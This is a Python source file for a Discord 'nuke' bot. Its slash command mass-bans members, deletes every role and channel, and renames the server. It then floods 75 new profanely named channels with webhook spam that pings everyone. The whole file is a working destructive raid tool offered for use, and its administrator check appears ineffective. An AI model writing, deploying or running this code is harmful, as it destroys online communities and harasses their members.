import os
import asyncio
import aiohttp
import discord
from discord import app_commands
from discord.ext import commands

DEFAULT_SPAM = """|| @everyone @here || 
⢠⣤⣤⠀⠀⠀⠀⠀⢠⣤⣤⠀⠀⢠⣤⣤⣤⣤⣤⣤⣤⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⠰⣿⣿⡟⠛⠛⠛⢿⣿⣷⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⠸⣿⣿⡇⠀⠀⠀⠀⣿⣿⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⢘⣿⣿⡇⠀⠀⣀⣠⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⡄⠀⠀⠀⠀⣼⣿⡿⠀⠀⢨⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⢻⣿⣿⣦⣤⣤⣾⣿⣿⠃⠀⠀⠰⣿⣿⡇⠀⠀⠙⣿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠉⠛⠛⠿⣟⣛⣋⠀⠀⠀⠀⠘⠛⠛⠃⠀⠀⠀⠈⠛⠛⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢀⣤⣶⣿⣿⣿⣶⣶⣤⡀⠀⠀⠀⠀⠀⣰⣶⣶⣦⠀⠀⠀⠀⠐⣶⣶⣆⠀⠀⠀⠀⢠⣶⣶⠆
⠀⠀⣴⣿⣿⠟⠉⠉⠉⠉⠻⠟⠁⠀⠀⠀⠀⣰⣿⡿⢿⣿⣆⠀⠀⠀⠀⠘⢿⣿⣦⠀⠀⣠⣿⣿⠃⠀
⠀⢸⣿⣿⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⠃⠈⣿⣿⡆⠀⠀⠀⠀⠈⢿⣿⣷⣰⣿⡿⠁⠀⠀
⠀⢸⣿⣿⡆⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⢠⣿⣿⣃⣀⣀⣸⣿⣿⡆⠀⠀⠀⠀⠀⠻⣿⣿⡟⠁⠀⠀⠀
⠀⠀⢻⣿⣿⡄⠀⠀⠀⠀⣿⣿⡇⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀
⠀⠀⠈⠻⢿⣿⣿⣶⣾⣿⣿⡿⠇⠀⣼⣿⣟⠁⠀⠀⠀⠀⠀⠀⢻⣿⣷⡀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠉⠉⠉⠉⠀⠀⠀⠈⠉⠉⠁⠀⠀⠀⠀⠀⠀⠈⠉⠉⠁⠀⠀⠀⠀⠉⠉⠁⠀⠀⠀⠀"""

class NukeModal(discord.ui.Modal, title="Confirm Nuke"):
    confirm = discord.ui.TextInput(label="Type YES", placeholder="YES", required=True, max_length=3)
    ban = discord.ui.TextInput(label="Ban members? (yes/no)", placeholder="yes", required=True, max_length=3)
    custom_msg = discord.ui.TextInput(
        label="Spam Message (Optional)",
        placeholder="Leave blank for default ASCII",
        required=False,
        style=discord.TextStyle.paragraph,
        max_length=2000
    )

    def __init__(self, bot):
        super().__init__()
        self.bot = bot

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)
        
        if self.confirm.value.upper() != "YES":
            return
        
        ban_enabled = self.ban.value.lower() == "yes"
        spam_text = self.custom_msg.value if self.custom_msg.value.strip() else DEFAULT_SPAM
        
        await self.bot.run_nuke(interaction, ban_enabled, spam_text)

class NukeStartView(discord.ui.View):
    def __init__(self, bot, author):
        super().__init__(timeout=60)
        self.bot = bot
        self.author = author

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        return interaction.user.id == self.author.id

    @discord.ui.button(label="Confirm", style=discord.ButtonStyle.danger)
    async def open_form(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(NukeModal(self.bot))

class NukeBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.all()
        super().__init__(command_prefix="!", intents=intents)

    async def setup_hook(self):
        await self.tree.sync()

    async def on_ready(self):
        print(f"[*] Logged in as {self.user}")

    async def run_nuke(self, interaction: discord.Interaction, ban_enabled: bool, spam_text: str):
        guild = interaction.guild
        author_id = interaction.user.id
        bot_id = self.user.id
        owner_id = guild.owner_id

        counts = {"banned": 0, "channels": 0, "roles": 0, "created": 0}

        async with aiohttp.ClientSession() as session:
            headers = {
                "Authorization": f"Bot {self.http.token}",
                "Content-Type": "application/json"
            }

            # 1. BAN MEMBERS (Sending JSON body to fix the silent drop)
            if ban_enabled:
                async def ban_member(m_id):
                    try:
                        async with session.put(f"https://discord.com/api/v10/guilds/{guild.id}/bans/{m_id}", headers=headers, json={}) as resp:
                            if resp.status in (201, 204):
                                counts["banned"] += 1
                    except: pass
                await asyncio.gather(*(ban_member(m.id) for m in guild.members if m.id not in (bot_id, author_id, owner_id) and not m.bot))

            # 2. DELETE ROLES
            async def delete_role(r_id):
                try:
                    async with session.delete(f"https://discord.com/api/v10/guilds/{guild.id}/roles/{r_id}", headers=headers) as resp:
                        if resp.status == 204:
                            counts["roles"] += 1
                except: pass
            await asyncio.gather(*(delete_role(r.id) for r in guild.roles if not r.is_default() and not r.managed))

            # 3. RENAME SERVER
            try:
                await session.patch(f"https://discord.com/api/v10/guilds/{guild.id}", headers=headers, json={"name": "bye"})
            except: pass

            # 4. DELETE CHANNELS
            async def delete_channel(c_id):
                try:
                    async with session.delete(f"https://discord.com/api/v10/channels/{c_id}", headers=headers) as resp:
                        if resp.status == 200:
                            counts["channels"] += 1
                except: pass
            await asyncio.gather(*(delete_channel(c.id) for c in guild.channels))

            # 5. CREATE CHANNELS AND SPAM VIA WEBHOOK
            payload = {
                "content": spam_text,
                "allowed_mentions": {
                    "parse": ["everyone", "here"],
                    "users": [],
                    "roles": []
                }
            }
            
            async def create_and_spam(_i):
                try:
                    # Create Channel
                    async with session.post(f"https://discord.com/api/v10/guilds/{guild.id}/channels", headers=headers, json={"name": "𝐅𝐔𝐂𝐊𝐄𝐃-𝐁𝐘-𝐋𝐄𝐌𝐎𝐍", "type": 0}) as resp:
                        if resp.status == 201:
                            ch_id = (await resp.json())["id"]
                            
                            # Create Webhook
                            async with session.post(f"https://discord.com/api/v10/channels/{ch_id}/webhooks", headers=headers, json={"name": "𝐘𝐎𝐔 𝐓𝐇𝐈𝐍𝐊 𝐘𝐎𝐔 𝐀𝐑𝐄 𝐒𝐀𝐅𝐄?"}) as wh_resp:
                                if wh_resp.status == 200:
                                    wh_data = await wh_resp.json()
                                    wh_id = wh_data["id"]
                                    wh_token = wh_data["token"]
                                    
                                    # Spam 10 pings via Webhook
                                    raw_url = f"https://discord.com/api/v10/webhooks/{wh_id}/{wh_token}"
                                    for _ in range(10):
                                        await session.post(raw_url, json=payload)
                                        
                                    counts["created"] += 1
                except: pass

            # Fire 75 channels
            await asyncio.gather(*(create_and_spam(i) for i in range(75)))

        # REPORT
        try:
            await interaction.followup.send(
                f"☢️ **COMPLETE**\nbanned: {counts['banned']}\ndeleted: {counts['channels']} ch · {counts['roles']} roles\ncreated: {counts['created']} channels",
                ephemeral=True
            )
        except: pass

bot = NukeBot()

@bot.tree.command(name="nuke", description="Wipe the server")
@commands.has_permissions(administrator=True)
async def nuke_cmd(interaction: discord.Interaction):
    await interaction.response.defer(ephemeral=True)
    
    embed = discord.Embed(
        title="☢️ Confirm", 
        description="Wipe this server?",
        color=discord.Color.dark_gray()
    )
    view = NukeStartView(bot, interaction.user)
    
    await interaction.followup.send(embed=embed, view=view, ephemeral=True)

if __name__ == "__main__":
    bot.run(os.environ["DISCORD_TOKEN"])
